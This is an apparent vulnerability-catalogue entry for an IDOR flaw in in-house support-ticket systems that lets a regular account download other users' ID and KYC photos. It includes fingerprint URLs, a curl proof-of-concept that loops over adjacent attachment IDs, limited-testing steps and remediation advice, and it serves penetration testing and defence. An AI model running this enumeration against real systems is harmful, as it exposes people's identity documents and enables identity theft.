---
title: Support Ticket Attachment IDOR Download (ID Photos / KYC Documents)
cve: None (business logic)
severity: high
cvss: 8.2
product: In-house support ticket system
versions: Any
ports: 80, 443
keywords: ticket, attachment, IDOR, ID document, kyc, download
entry: /api/support/attachment?fileId=
verified: false
sources: Compiled from public sources (business logic, no CVE)
---

## Fingerprint

```
GET /api/support/ticket/{id}
GET /api/support/attachment?id=123
GET /upload/kyc/2026/xx.jpg
```

## Prerequisites

- A regular member account (able to create tickets / upload attachments).

## PoC

```bash
# 1) Create a ticket with an attachment, get your own fileId
curl -s -X POST https://target/api/support/ticket -H "Authorization: Bearer <t>" \
  -F 'title=test' -F 'file=@/tmp/a.jpg'
# Note the attachment id/url from the response

# 2) Change fileId to adjacent values (try both sequential and timestamp-based naming)
for i in 1001 1002 1003 1004; do
  code=$(curl -s -o /tmp/x.jpg -w '%{http_code}' "https://target/api/support/attachment?id=$i" -H "Authorization: Bearer <t>")
  echo "$i $code $(stat -c%s /tmp/x.jpg)"; file /tmp/x.jpg
done
# Verdict: 200 and returns someone else's image (jpg/png header) = hit
```

## Exploitation Steps

1. First confirm whether the attachment URL is an id or a path (for path-based, try path traversal);
2. Enumerate a small range (10 items) to confirm the IDOR; do not bulk-download ID documents;
3. A hit constitutes "bulk personal information disclosure"; in the report, describe only the count and types;
4. Evidence: HTTP headers + file type of one other user's attachment, with content redacted.

## Remediation and Mitigation

- Verify ownership on attachment download (ticket.user_id = token.uid, or support agent role);
- Use non-enumerable random ids; add short-lived signed URLs for attachments.

## References

- OWASP API1 BOLA; CWE-639.
